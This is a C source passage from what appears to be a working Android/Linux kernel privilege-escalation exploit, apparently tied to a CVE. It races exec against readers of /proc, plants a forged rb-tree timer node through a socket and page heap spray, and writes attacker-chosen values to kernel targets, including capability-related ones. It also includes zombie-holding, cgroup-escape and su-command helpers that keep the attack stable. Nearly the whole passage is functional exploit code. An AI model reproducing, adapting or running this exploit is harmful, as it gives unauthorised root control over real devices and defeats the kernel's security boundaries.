    atomic_store(&g_stop, 0);
    atomic_store(&g_abort, 0);
    atomic_store(&g_reader_slot, 0);
    pin(2);
    prctl(PR_SET_DUMPABLE, 1, 0, 0, 0);
    snprintf(path, sizeof(path), "/proc/%d/personality", (int)getpid());
    snprintf(alt, sizeof(alt), "/proc/%d/syscall", (int)getpid());

    for (int i = 0; i < READER_THREADS; i++) {
        const char *p1 = (i & 1) ? alt : path;
        const char *p2 = (i & 1) ? path : alt;
        int fd = open(p1, O_RDONLY);
        if (fd < 0)
            fd = open(p2, O_RDONLY);
        if (fd >= 0)
            g_reader_fds[ok_fds++] = fd;
    }

    for (int i = 0; i < ok_fds; i++) {
        if (spawn_vm_helper(reader_fn) < 0)
            break;
        nspawn++;
    }

    /* Warmup gate before any timer or exec setup: require enough independent
     * fds/readers and confirmed positive-byte seq reads (proof that readers
     * enter proc_pid_* show() and hold exec_update_lock for read). Failure
     * aborts child cleanly before timers exist, with no held zombie. */
    usleep(30000);
    for (int i = 0; i < nspawn; i++)
        good_sum += g_reader_iters[i];
    if (ok_fds < READER_OK_MIN || nspawn < READER_OK_MIN || good_sum < 200) {
        atomic_store(&g_abort, 1);
        _exit(116);
    }

    if (spawn_vm_helper(killer_fn) < 0)
        _exit(117);

    sigemptyset(&set); sigaddset(&set, SIGRTMIN);
    pthread_sigmask(SIG_BLOCK, &set, NULL);
    if (pthread_create(&th, NULL, exec_thread, NULL))
        _exit(114);
    for (;;) sched_yield();
}

static int wait_zombie(pid_t pid, siginfo_t *si)
{
    struct timespec pause = { .tv_nsec = 10000000 };
    for (int i = 0; i < 400; i++) {
        memset(si, 0, sizeof(*si));
        if (waitid(P_PID, (id_t)pid, si, WEXITED | WNOHANG | WNOWAIT))
            return -1;
        if (si->si_pid == pid) return 0;
        nanosleep(&pause, NULL);
    }
    return -1;
}

static long now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

static int ksu_su_cmd(const char *cmd, char *out, size_t outsz);

static int cgroup_move(pid_t pid)
{
    char b[16];
    int fd, n;

    n = snprintf(b, sizeof(b), "%d", (int)pid);
    fd = open("/sys/fs/cgroup/cgroup.procs", O_WRONLY);
    if (fd < 0)
        return -1;
    if (write(fd, b, (size_t)n) != n) {
        close(fd);
        return -1;
    }
    close(fd);
    return 0;
}

/*
 * adbd's service cgroup is killed when the manager restarts adbd (soft
 * reboot).  A parked worker owns an unrepaired stale-timer zombie; if that
 * kill reaches the worker, init reaps the zombie and panics.  Move the worker
 * and its keeper into the root cgroup, which the service kill does not cover.
 * The root cgroup is exempt from the no-internal-process rule.
 */
static void cgroup_detach(void)
{
    char cmd[256], out[256], comm[32] = {0};
    pid_t me = getpid(), keeper = getppid();
    int fd;

    if (keeper > 1) {
        snprintf(cmd, sizeof(cmd), "/proc/%d/comm", (int)keeper);
        fd = open(cmd, O_RDONLY);
        if (fd < 0) {
            keeper = 0;
        } else {
            ssize_t n = read(fd, comm, sizeof(comm) - 1);

            close(fd);
            if (n <= 0 || !strstr(comm, "mroot-keeper"))
                keeper = 0;
        }
    } else {
        keeper = 0;
    }

    if (geteuid() == 0) {
        int moved = cgroup_move(me) == 0;

        if (keeper && cgroup_move(keeper) != 0)
            moved = 0;
        if (moved) {
            logf("[life] cgroup detach worker=%d keeper=%d\n",
                 (int)me, (int)keeper);
            return;
        }
    }

    if (keeper)
        snprintf(cmd, sizeof(cmd),
                 "echo %d > /sys/fs/cgroup/cgroup.procs; "
                 "echo %d > /sys/fs/cgroup/cgroup.procs",
                 (int)me, (int)keeper);
    else
        snprintf(cmd, sizeof(cmd),
                 "echo %d > /sys/fs/cgroup/cgroup.procs", (int)me);

    if (ksu_su_cmd(cmd, out, sizeof(out)) == 0)
        logf("[life] cgroup detach worker=%d keeper=%d\n",
             (int)me, (int)keeper);
    else
        logf("[!] cgroup detach failed: %s\n", out);
}

static int read_tc_param_int(const char *name, int *out)
{
    char path[128], buf[32];
    int fd, n, val;

    snprintf(path, sizeof(path), "/sys/module/a17tclean/parameters/%s", name);
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return -1;
    n = (int)read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    buf[n] = 0;
    if (sscanf(buf, "%d", &val) != 1)
        return -1;
    *out = val;
    return 0;
}

/* Non-reaping WNOWAIT check for whether worker still has any unreaped zombies. */
static int worker_has_zombie_children(void)
{
    siginfo_t si;

    memset(&si, 0, sizeof(si));
    if (waitid(P_ALL, 0, &si, WEXITED | WNOHANG | WNOWAIT) != 0)
        return 0;
    return si.si_pid != 0;
}

/*
 * Reap held zombies only after the a17tclean kernel module (loaded by the
 * escalated bridge child) has verified in kernel context that zero dirty CPU
 * timerqueue rbtree roots remain on any zombie task or zombie-only signal.
 * Once cleaned, posix_cpu_timers_exit()/posix_cpu_timers_exit_group() are no-ops
 * on reap, so reaping is safe and worker/keeper can exit cleanly instead of
 * parking forever (a parked holder was SIGKILLed by Android init during normal
 * reboot shutdown and reaped dirty zombies into a kernel panic).
 * Any verification failure leaves g_held > 0 so park_forever() still protects.
 */
static int a17_reap_cleaned_zombies(void)
{
    int rd = -1, reaped = 0, left;
    long t0;

    if (read_tc_param_int("remaining_dirty", &rd) != 0 || rd != 0) {
        logf("[-] a17tclean remaining_dirty=%d unavailable/nonzero; keeping holders parked\n", rd);
        return 0;
    }
    t0 = now_ms();
    while (now_ms() - t0 < 5000L) {
        int st;
        pid_t p;

        while ((p = waitpid(-1, &st, WNOHANG)) > 0)
            reaped++;
        if (!worker_has_zombie_children())
            break;
        usleep(50000);
    }
    left = worker_has_zombie_children();
    rd = -1;
    (void)read_tc_param_int("remaining_dirty", &rd);
    if (rd == 0 && !left) {
        logf("[a17clean] reaped %d clean zombies; remaining_dirty=0 and no zombie children left, clean exit\n",
             reaped);
        g_held = 0;
        return 1;
    }
    logf("[-] a17clean post-clean reap incomplete (reaped=%d remaining_dirty=%d left=%d); keeping holders parked\n",
         reaped, rd, left);
    return 0;
}

static void park_forever(const char *why)
{
    /*
     * A failure path also parks.  Tell the runner before parking: the
     * pipeline closes its read end as soon as it sees KSU_CHAIN_OK/FAIL, so
     * any later output would be lost (and was the original SIGPIPE death).
     */
    log_worker_stat();
    if (!g_status_sent) {
        logf("KSU_CHAIN_HELD\n");
        logf("KSU_CHAIN_FAIL\n");
    }
    logf("[!] %s -- parking without reap (zombie held)\n", why);
    fflush(stdout);
    cve_lifecycle_mark_parked();
    if (g_held && g_root_ok)
        cgroup_detach();
    for (;;)
        pause();
}

static void hold_zombie(void)
{
    if (!g_held)
        g_held_since = now_ns();
    g_held++;
}

/*
 * A held zombie is only safe while this worker is alive: the keeper is the
 * subreaper, so if the worker is killed the placeholder is adopted and its
 * stale timer node can be reaped by init, which panics.  Do not keep running
 * with held zombies indefinitely; park (which keeps the worker alive and
 * stops touching anything) once a hold has lasted a minute.
 */
static void held_timeout_check(void)
{
    if (g_held && g_held_since &&
        now_ns() - g_held_since > 60000000000ULL)
        park_forever("held zombie timeout");
}

/*
 * The verify abort must not exit while the last plant child could still
 * hold an armed timer.  run_plant reaps every victim it does not hold, so
 * this is a no-op on the normal paths; if the victim is somehow still
 * alive, kill and reap it before the caller gives up.
 */
static void confirm_victim_reaped(void)
{
    int st;

    if (g_last_victim <= 0)
        return;
    if (waitpid(g_last_victim, &st, WNOHANG) == 0) {
        kill(g_last_victim, SIGKILL);
        waitpid(g_last_victim, &st, 0);
    }
}

/*
 * The stale timer node is at V+0x78.  A send of at most 32 KiB is copied
 * sequentially into page fragments, each starting at page offset 0.  If the
 * target page is page q of that send (q = 0..7), the node lands at payload
 * offset q*PAGE + (V & 0xfff) + 0x78.  q is independent of the physical
 * allocation base, so writing a node at every q covers order-1/2/3 blocks,
 * a lower base after buddy coalescing, and order fallback into multiple
 * fragments.  Each copy is a complete rb node: parent_color, rb_right = 0,
 * rb_left = target.
 *
 * PLANT_ZERO / PLANT_SELINUX: parent_color = 0.
 * PLANT_PTR: parent_color = A (RB_EMPTY self-parent), writes A to target.
 */
static void build_nodes(unsigned char *buf, unsigned long long V,
                        unsigned long long A, unsigned long long target, int kind)
{
    size_t base = (size_t)(V & 0xfff);

    memset(buf, 0, SPRAY_MAX);
    for (int p = 0; p < 8; p++) {
        size_t off = (size_t)p * PAGE + base + 0x78;

        *(unsigned long long *)(buf + off + 0x00) =
            (kind == PLANT_PTR) ? A : 0;
        *(unsigned long long *)(buf + off + 0x08) = 0;
        *(unsigned long long *)(buf + off + 0x10) = target;
    }
}

#define SPRAY_THREADS 8
#define ANON_LEN (16u << 20)
#define SPRAY_SOCKS 8192
static _Atomic int g_burst, g_stop_spray, g_cancel;
static int g_pool[SPRAY_SOCKS][2];
static int g_pool_n;
static int g_rawfd[8] = { -1, -1, -1, -1, -1, -1, -1, -1 };
static pthread_t g_spray_th[SPRAY_THREADS];
static int g_spray_n;
static int g_spray_done_n;

struct spray_arg {
    unsigned char *payload;
    int sock_first, sock_count, cpu;
    int actual_cpu;
    int tid;
    unsigned sends;
    void *map;
    size_t map_len;
    unsigned pages;
};

static struct spray_arg g_spray_args[SPRAY_THREADS];
/*
 * 4096 goes through alloc_skb_with_frags()'s order-0 fallback
 * (alloc_page(gfp_mask), no __GFP_COMP) and is unmovable, so it competes
 * for the freed slab page through the same pcp/buddy path as another
 * process' order-0 fallback.
 */
static const size_t g_send_len[4] = { 8192, 16384, 32768, 4096 };

static void ensure_pool(void)
{
    int snd = 16 << 20;

    if (g_pool_n)
        return;
    for (int i = 0; i < SPRAY_SOCKS; i++) {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_pool[i]))
            break;
        setsockopt(g_pool[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        setsockopt(g_pool[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
        g_pool_n++;
    }
    if (!g_pool_n)
        park_forever("no spray sockets");
}

static void ensure_raw(void)
{
    for (int cpu = 0; cpu < 8; cpu++) {
        char path[128];

        if (g_rawfd[cpu] >= 0)
            continue;
        snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        g_rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
    }
}

static long read_fd(int fd, unsigned char *buf, size_t cap)
{
    size_t tot = 0;

    if (fd < 0)
        return 0;
    while (tot < cap) {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    return (long)tot;
}

#define FUTEX_WAIT_PRIVATE 128
#define FUTEX_WAKE_PRIVATE 129

static void spray_wake(void)
{
    atomic_store(&g_burst, 1);
    syscall(SYS_futex, (int *)&g_burst, FUTEX_WAKE_PRIVATE, 1 << 30,
            NULL, NULL, 0);
}

static void spray_wait(void)
{
    while (!atomic_load(&g_burst) && !atomic_load(&g_cancel)) {
        struct timespec ts;

        /*
         * A 1 ms timeout keeps the pinned CPUs out of deep idle, so the
         * real wake does not pay the ~1.6 ms C-state exit latency seen on
         * the big cores with a long timeout.
         */
        ts.tv_sec = 0;
        ts.tv_nsec = 1000000;
        syscall(SYS_futex, (int *)&g_burst, FUTEX_WAIT_PRIVATE, 0,
                &ts, NULL, 0);
    }
}

static void *spray_thread(void *x)
{
    struct spray_arg *a = x;
    int w = 0;

    pin(a->cpu);
    a->actual_cpu = sched_getcpu();
    a->tid = (int)syscall(SYS_gettid);
    a->sends = 0;
    /*
     * Threads are parked on the futex before the exec gate; waking them
     * after mm_page_free avoids pthread_create/mmap and pipe wake latency
     * in the tiny free-to-realloc window.
     */
    spray_wait();
    if (atomic_load(&g_cancel))
        return NULL;
    size_t off = 0;

    while (!atomic_load(&g_stop_spray) &&
           (w < a->sock_count || off < a->map_len)) {
        if (w < a->sock_count) {
            int k = a->sock_first + w;

            (void)send(g_pool[k][0], a->payload,
                       g_send_len[w % 4], MSG_DONTWAIT);
            w++;
        }
        if (off < a->map_len) {
            memcpy((char *)a->map + off, a->payload, PAGE);
            off += PAGE;
            a->pages++;
        }
    }
    a->sends = (unsigned)w;
    return NULL;
}

static void start_spray_threads(unsigned char *payload)
{
    int per;

    if (g_spray_n)
        return;
    /*
     * The previous plant's anon pages may only be released now: the reap
     * that consumes the fake node happens before the next plant starts.
     */
    for (int i = 0; i < SPRAY_THREADS; i++) {
        if (g_spray_args[i].map)
            munmap(g_spray_args[i].map, g_spray_args[i].map_len);
        g_spray_args[i].map = NULL;
        g_spray_args[i].map_len = 0;
    }
    atomic_store(&g_burst, 0);
    atomic_store(&g_stop_spray, 0);
    atomic_store(&g_cancel, 0);
    g_spray_n = 0;
    per = g_pool_n / SPRAY_THREADS;
    if (per <= 0)
        per = 1;
    for (int i = 0; i < SPRAY_THREADS; i++) {
        void *m = mmap(NULL, ANON_LEN, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);

        g_spray_args[i].payload = payload;
        g_spray_args[i].sock_first = i * per;
        g_spray_args[i].sock_count = per;
        g_spray_args[i].cpu = i;
        g_spray_args[i].map = m == MAP_FAILED ? NULL : m;
        g_spray_args[i].map_len = m == MAP_FAILED ? 0 : ANON_LEN;
        if (pthread_create(&g_spray_th[i], NULL, spray_thread,
                           &g_spray_args[i])) {
            if (m != MAP_FAILED)
                munmap(m, ANON_LEN);
            break;
        }
        g_spray_n++;
    }
    if (!g_spray_n)
        park_forever("no spray threads");
}

static void stop_spray_threads(void)
{
    atomic_store(&g_cancel, 1);
    atomic_store(&g_stop_spray, 1);
    spray_wake();
    g_spray_done_n = g_spray_n;
    for (int i = 0; i < g_spray_n; i++)
        pthread_join(g_spray_th[i], NULL);
    g_spray_n = 0;
}

struct target_alloc {
    int seen;
    unsigned long long ts, pfn, gfp;
    unsigned order, migratetype;
    int pid, cpu;
    size_t off;
};

/*
 * The requested send order is only a hint: alloc_skb_with_frags() decrements
 * order on allocation failure, and a 32 KiB send can become several smaller
 * fragments.  Accept any order 0..3 whose allocation range covers the target
 * page; the 8-page payload already has a node for every possible fragment
 * page index.  off_out is only a diagnostic relative offset.
 */
static int target_cover(unsigned long long alloc_pfn, unsigned order,
                        unsigned long long target_pfn, unsigned long long V,
                        size_t *off_out)
{
    unsigned long long npages, off;

    if (order > 3)
        return 0;
    if (order == 0) {
        if (target_pfn != alloc_pfn)
            return 0;
        off = (V & 0xfff) + 0x78;
    } else {
        npages = 1ULL << order;
        if (target_pfn < alloc_pfn || target_pfn >= alloc_pfn + npages)
            return 0;
        off = ((target_pfn - alloc_pfn) << 12) + (V & 0xfff) + 0x78;
    }
    if (off + 0x18 > ((unsigned long long)PAGE << order) ||
        off + 0x18 > SPRAY_MAX)
        return 0;
    if (off_out)
        *off_out = (size_t)off;
    return 1;
}

static int alloc_covers(unsigned long long pfn, unsigned order,
                        unsigned long long target)
{
    return order <= 3 && target >= pfn && target < pfn + (1ULL << order);
}

/*
 * A candidate is unusable when the last allocation covering its target page
 * is a foreign order>=2 block.  Only judge this when the victim slab's own
 * allocation is present in this round's trace; a prefilled slab has unknown
 * provenance and is left to the retry/steal logic.
 */
static int pre_alloc_covered(unsigned long long target_pfn,
                             unsigned long long slab_pfn, int etid)
{
    unsigned long long last_ts = 0;
    int slab_own_seen = 0;
    int covered = 0;

    for (int i = 0; i < g_palloc_n; i++) {
        struct page_alloc_ev *pe = &g_palloc[i];

        if (pe->pfn == slab_pfn &&
            pe->order == 1U && pe->pid == etid)
            slab_own_seen = 1;
    }
    if (!slab_own_seen)
        return 0;
    for (int i = 0; i < g_palloc_n; i++) {
        struct page_alloc_ev *pe = &g_palloc[i];

        if (pe->tstamp < last_ts ||
            !alloc_covers(pe->pfn, pe->order, target_pfn))
            continue;
        last_ts = pe->tstamp;
        covered = !(pe->pfn == slab_pfn &&
                    pe->order == 1U &&
                    pe->pid == etid);
    }
    return covered;
}

/* The victim slab's own order-1 allocation is in this round's trace. */
static int slab_alloc_seen(unsigned long long slab_pfn)
{
    for (int i = 0; i < g_palloc_n; i++)
        if (g_palloc[i].pfn == slab_pfn)
            return 1;
    return 0;
}

static int target_alloc_matches(const struct ev *e,
                                unsigned long long slab_pfn,
                                unsigned long long target_pfn,
                                unsigned long long V, size_t *off_out)
{
    size_t off = 0;

    if (e->type != EV_MM_PAGE_ALLOC)
        return 0;
    if (e->pfn == slab_pfn || e->pfn == target_pfn) {
        (void)target_cover(e->pfn, e->order, target_pfn, V, &off);
        if (off_out)
            *off_out = off;
        return 1;
    }
    return target_cover(e->pfn, e->order, target_pfn, V, off_out);
}

/*
 * Keep matching allocations in timestamp order up to 64 entries.  The array
 * is not a ring: the first entry after free_ts must never be overwritten by
 * later matches.  The caller selects that first entry after free_ts.
 */
static void note_target_alloc(struct target_alloc *arr, int *n,
                              const struct ev *e, int cpu,
                              unsigned long long slab_pfn,
                              unsigned long long target_pfn,
                              unsigned long long V)
{
    size_t off = 0;

    if (*n >= 64 || !target_alloc_matches(e, slab_pfn, target_pfn, V, &off))
        return;
    arr[*n].seen = 1;
    arr[*n].ts = e->tstamp;
    arr[*n].pfn = e->pfn;
    arr[*n].gfp = e->gfp;
    arr[*n].order = e->order;
    arr[*n].migratetype = e->migratetype;
    arr[*n].pid = e->pid;
    arr[*n].cpu = cpu;
    arr[*n].off = off;
    (*n)++;
}

static int is_spray_data_page(const struct ev *e)
{
    if (e->type != EV_MM_PAGE_ALLOC)
        return 0;
    if (e->order == 0 && (e->gfp & 0x8ULL) && !(e->gfp & 0x400000ULL))
        return 1;
    return e->order <= 3 && (e->gfp & 0x400000ULL) &&
        (e->order == 0 || (e->gfp & 0x40000ULL)) &&
        !(e->gfp & 0x18ULL);
}

static int spray_tid_match(int pid)
{
    int n = g_spray_n ? g_spray_n : g_spray_done_n;

    for (int i = 0; i < n; i++)
        if (g_spray_args[i].tid == pid)
            return 1;
    return 0;
}

/*
 * Diagnostic (CVE98260_DIAG_FREE_SCAN=1): after the spray threads have been
 * joined, look for a free of the page reported as the hit, and for any later
 * allocation covering it, inside [hit_ts, join_done].  The join waits for
 * every in-flight send, so an skb allocated and then freed on the same send
 * is already recorded.  Read-only, and the window ends at join_done rather
 * than at trace_stop().  Disabled by default.
 */
#define DIAG_FREE_MAX  16
#define DIAG_ALLOC_MAX 64

static int diag_free_scan_enabled(void)
{
    static int on = -1;

    if (on < 0) {
        const char *s = getenv("CVE98260_DIAG_FREE_SCAN");

        on = s && *s && *s != '0';
    }
    return on;
}

static int diag_free_test_enabled(void)
{
    static int on = -1;

    if (on < 0) {
        const char *s = getenv("CVE98260_DIAG_FREE_TEST");

        on = s && *s && *s != '0';
    }
    return on;
}

/*
 * Sensitivity check for the free scan (CVE98260_DIAG_FREE_TEST=1): drop
 * every spray mapping just before the join so an anon hit page is freed
 * inside the scanned window.  The scan must then report free_after_hit > 0;
 * a 0 there means the scan itself cannot see a free and every 0/0 result is
 * a false negative.
 */
static void diag_perturb_spray_maps(void)
{
    for (int i = 0; i < g_spray_n; i++)
        if (g_spray_args[i].map && g_spray_args[i].map_len)
            madvise(g_spray_args[i].map, g_spray_args[i].map_len,
                    MADV_DONTNEED);
    logf("[diag] diag=1 event=perturb spray_n=%d\n", g_spray_n);
}

static int diag_wait_reap_enabled(void)
{
    static int on = -1;

    if (on < 0) {
        const char *s = getenv("CVE98260_DIAG_WAIT_REAP");

        on = s && *s && *s != '0';
    }
    return on;
}

static void diag_scan_hit_page(unsigned char *raw, struct ev *evs,
                               unsigned long long target_pfn,
                               unsigned long long hit_ts,
                               unsigned long long join_ts,
                               unsigned long long end_ts)
{
    unsigned long long free_ts[DIAG_FREE_MAX];
    unsigned long long alloc_ts[DIAG_ALLOC_MAX], alloc_gfp[DIAG_ALLOC_MAX];
    unsigned alloc_order[DIAG_ALLOC_MAX];
    int alloc_pid[DIAG_ALLOC_MAX];
    unsigned long long first_free = 0, first_alloc = 0, first_gfp = 0;
    unsigned first_order = 0;
    int first_pid = -1, nf = 0, na = 0, alloc_after_free = 0;

    for (int cpu = 0; cpu < 8; cpu++) {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);
        int k = m > 0 ? parse_events(raw, (size_t)m, evs, 400000) : 0;

        for (int j = 0; j < k; j++) {
            struct ev *e = &evs[j];

            if (e->tstamp < hit_ts || e->tstamp > end_ts)
                continue;
            if (e->type == EV_MM_PAGE_FREE &&
                alloc_covers(e->pfn, e->order, target_pfn)) {
                if (nf < DIAG_FREE_MAX)
                    free_ts[nf++] = e->tstamp;
            } else if (e->type == EV_MM_PAGE_ALLOC &&
                       alloc_covers(e->pfn, e->order, target_pfn)) {
                if (na < DIAG_ALLOC_MAX) {
                    alloc_ts[na] = e->tstamp;
                    alloc_gfp[na] = e->gfp;
                    alloc_order[na] = e->order;
                    alloc_pid[na] = e->pid;
                    na++;
                }
            }
        }
    }
    for (int i = 0; i < nf; i++)
        if (!first_free || free_ts[i] < first_free)
            first_free = free_ts[i];
    for (int i = 0; first_free && i < na; i++) {
        if (alloc_ts[i] < first_free)
            continue;
        alloc_after_free++;
        if (!first_alloc || alloc_ts[i] < first_alloc) {
            first_alloc = alloc_ts[i];
            first_gfp = alloc_gfp[i];
            first_order = alloc_order[i];
            first_pid = alloc_pid[i];
        }
    }
    logf("[diag] diag=1 target_pfn=%#llx hit_ts=%llu join_ts=%llu "
         "scan_end_ts=%llu free_after_hit=%d alloc_after_hit=%d "
         "alloc_after_free=%d first_free_ts=%llu first_alloc_ts=%llu "
         "alloc_order=%u alloc_gfp=%#llx alloc_pid=%d\n",
         target_pfn, hit_ts, join_ts, end_ts, nf, na, alloc_after_free,
         first_free, first_alloc, first_order, first_gfp, first_pid);
}

struct plant_res { unsigned long long V, A, slab_pfn; int ok; };

static void run_plant(unsigned long long target, int kind, int tag,
                      struct plant_res *res, unsigned char *raw, struct ev *evs)
{
    int ready_p[2], ack_p[2], tid_p[2], pick_p[2];
    memset(res, 0, sizeof(*res));
    held_timeout_check();
    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p) || pipe(pick_p)) {
        logf("[-] plant%d pipe failed\n", tag);
        return;
    }
    g_defer_arm = (kind == PLANT_PTR);
    pid_t T = fork();
    if (T < 0) {
        logf("[-] plant%d fork failed\n", tag);
        return;
    }
    if (T > 0)
        g_last_victim = T;
    if (T == 0) {
        close(ready_p[0]); close(ack_p[1]); close(tid_p[0]); close(pick_p[1]);
        g_ready_w = ready_p[1]; g_ack_r = ack_p[0]; g_tid_w = tid_p[1];
        g_pick_r = pick_p[0];
        run_target();
        _exit(115);
    }
    close(ready_p[1]); close(ack_p[0]); close(tid_p[1]); close(pick_p[0]);
    char ch;
    if (read(ready_p[0], &ch, 1) != 1) {
        int st = 0;
        int pr = waitpid(T, &st, 0);

        logf("[-] plant%d trigger never ready (child_status=%d, waitpid=%d); aborted before timers\n",
             tag, WIFEXITED(st) ? WEXITSTATUS(st) : -1, pr);
        return;
    }
    trace_start();
    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] ack failed\n");
    int etid = 0;
    if (read(tid_p[0], &etid, sizeof(etid)) != sizeof(etid))
        logf("[-] exec tid not received\n");

    /*
     * Parse the timer allocations while the exec thread waits at the
     * pre-exec gate.  The trace must contain every timer allocation: the
     * index of timers[] is the index the child will arm, so an incomplete
     * capture would select the wrong timer.  Rejecting here exits the child
     * before exec: no stale timer and no held zombie.
     */
    unsigned long long timers[NTIMERS];
    unsigned long long V = 0, site0 = 0;
    int nrec = 0, c = 0;

    g_palloc_n = 0;
    for (int attempt = 0; attempt < 8 && nrec < NTIMERS; attempt++) {
        long n;
        int k;

        usleep(20000);
        n = read_cpu(g_cpu, raw, 48u << 20);
        k = n > 0 ? parse_events(raw, (size_t)n, evs, 400000) : 0;
        c = k;
        for (int i = 0; i < k && nrec < NTIMERS; i++) {
            if (evs[i].type == EV_MM_PAGE_ALLOC)
                if (g_palloc_n < (int)(sizeof(g_palloc) / sizeof(g_palloc[0]))) {
                    struct page_alloc_ev *pe = &g_palloc[g_palloc_n++];

                    pe->pfn = evs[i].pfn;
                    pe->order = evs[i].order;
                    pe->gfp = evs[i].gfp;
                    pe->migratetype = evs[i].migratetype;
                    pe->tstamp = evs[i].tstamp;
                    pe->cpu = -1;
                    pe->pid = evs[i].pid;
                }
            if (ev_is_timer_alloc(&evs[i], etid)) {
                if (nrec == 0)
                    site0 = evs[i].site;
                timers[nrec++] = evs[i].ptr;
            }
        }
    }
    if (nrec != NTIMERS || !site0) {
        int go = -1;
        int st = 0;

        (void)write(pick_p[1], &go, sizeof(go));
        close(pick_p[1]);
        trace_stop();
        waitpid(T, &st, 0);
        logf("[-] plant%d captured=%d expected=%d; refusing to pick "
             "(child_status=%d)\n", tag, nrec, NTIMERS,
             WIFEXITED(st) ? WEXITSTATUS(st) : -1);
        return;
    }

    /*
     * A captured object address must at least be 8-byte aligned.  The
     * object size differs between 6.12 (0x100) and 6.1 (0x108), so do not
     * use TIMER_ALLOC as an alignment mask: it is not a power of two on
     * 6.1.  A misaligned value means the capture or the parser produced a
     * bogus pointer: the payload would be sprayed into the wrong page while
     * the hit still looks geometrically valid.  This covers address-parse
     * errors only, not index-order shifts (those keep the addresses
     * aligned).
     */
    for (int i = 0; i < nrec; i++) {
        if (timers[i] & 0x7ULL) {
            int go = -1;
            int st = 0;

            (void)write(pick_p[1], &go, sizeof(go));
            close(pick_p[1]);
            trace_stop();
            waitpid(T, &st, 0);
            logf("[-] plant%d misaligned timer address %#llx (size=%#llx); "
                 "refusing to pick (child_status=%d)\n", tag, timers[i],
                 (unsigned long long)TIMER_ALLOC,
                 WIFEXITED(st) ? WEXITSTATUS(st) : -1);
            return;
        }
    }

    /*
     * The child arms timers[pick]; a duplicate address in that array means
     * the capture repeated one record and dropped another, so every index
     * after the duplicate points at the wrong timer and the armed node is
     * not the one that gets sprayed.  Reject instead of picking a victim
     * whose mapping is known to be broken.
     */
    {
        unsigned long long dup = 0;

        for (int i = 0; i < nrec && !dup; i++)
            for (int j = i + 1; j < nrec; j++)
                if (timers[i] == timers[j]) {
                    dup = timers[i];
                    break;
                }
        if (dup) {
            int go = -1;
            int st = 0;

            (void)write(pick_p[1], &go, sizeof(go));
            close(pick_p[1]);
            trace_stop();
            waitpid(T, &st, 0);
            logf("[-] plant%d duplicate timer address %#llx; refusing to "
                 "pick (child_status=%d)\n", tag, dup,
                 WIFEXITED(st) ? WEXITSTATUS(st) : -1);
            return;
        }
    }

    /*
     * Pre-count timers per 8 KiB slab.  A slab that is not fully owned can
     * contain an object from another process, so its page may not be freed
     * with ours; only own == 32 slabs are candidates.
     */
    unsigned long long slab_base[NTIMERS];
    int slab_cnt[NTIMERS], own[NTIMERS];
    int nslab = 0;

    for (int i = 0; i < nrec; i++) {
        unsigned long long base = timers[i] & ~0x1fffULL;
        int s;

        for (s = 0; s < nslab; s++)
            if (slab_base[s] == base)
                break;
        if (s == nslab) {
            slab_base[s] = base;
            slab_cnt[s] = 0;
            nslab++;
        }
        slab_cnt[s]++;
    }
    for (int i = 0; i < nrec; i++) {
        unsigned long long base = timers[i] & ~0x1fffULL;

        own[i] = 0;
        for (int s = 0; s < nslab; s++)
            if (slab_base[s] == base) {
                own[i] = slab_cnt[s];
                break;
            }
    }

    int pick = -1;
    unsigned long long A = 0;
    int slab_need = (int)(0x2000 / TIMER_ALLOC);

    if (kind == PLANT_PTR) {
        /* Deferred-arm path: the parent may pick any candidate.  Prefer
         * bit16=1 with the sensitive CAP_SYS_ADMIN/CAP_MAC_ADMIN bits clear,
         * then any bit16=1 candidate. */
        for (int pass = 0; pass < 2 && pick < 0; pass++) {
            for (int i = 0; i < nrec; i++) {
                unsigned long long cand_a = timers[i] + 0x78;
                unsigned long long cand_pfn;

                if (!(cand_a & 0x10000ULL))
                    continue;
                if (pass == 0 &&
                    ((cand_a & (1ULL << 21)) || (cand_a & (1ULL << 33))))
                    continue;
                if (own[i] < slab_need)
                    continue;
                cand_pfn = (timers[i] - g_base) >> 12;
                if (pass == 0 && !slab_alloc_seen(cand_pfn & ~1ULL))
                    continue;
                if (pre_alloc_covered(cand_pfn, cand_pfn & ~1ULL, etid))
                    continue;
                pick = i;
                V = timers[i];
                A = cand_a;
                break;
            }
        }
    } else {
        /* Fixed-index path: restore the validated 2048 victim exactly. */
        pick = VICTIM_IDX;
        V = timers[pick];
        A = V + 0x78;
        if (own[pick] < slab_need)
            pick = -1;
    }
    if (pick < 0) {
        int go = -1;
        int st = 0;

        (void)write(pick_p[1], &go, sizeof(go));
        close(pick_p[1]);
        trace_stop();
        waitpid(T, &st, 0);
        logf("[-] plant%d no usable victim (kind=%d recs=%d); "
             "child_status=%d\n", tag, kind, nrec,
             WIFEXITED(st) ? WEXITSTATUS(st) : -1);
        return;
    }
    if (((V & 0xfffULL) + 0x78 + 24) > PAGE) {
        int go = -1;
        int st = 0;

        (void)write(pick_p[1], &go, sizeof(go));
        close(pick_p[1]);
        trace_stop();
        waitpid(T, &st, 0);
        logf("[-] plant%d node crosses page (V=%#llx); child_status=%d\n",
             tag, V, WIFEXITED(st) ? WEXITSTATUS(st) : -1);
        return;
    }
    int slab_own = own[pick];
    unsigned long long slide = site0 - STATIC_TIMER_SITE;
    if ((slide & 0xFFFULL) != 0) {
        int go = -1, st = 0;
        logf("[-] plant slide %#llx is not page-aligned; refusing write\n", slide);
        (void)write(pick_p[1], &go, sizeof(go));
        close(pick_p[1]);
        trace_stop();
        waitpid(T, &st, 0);
        return;
    }
    unsigned long long pfn = (V - g_base) >> 12;
    unsigned long long slab_pfn = pfn & ~1ULL;
    unsigned target_migratetype = 0, target_alloc_gfp = 0;
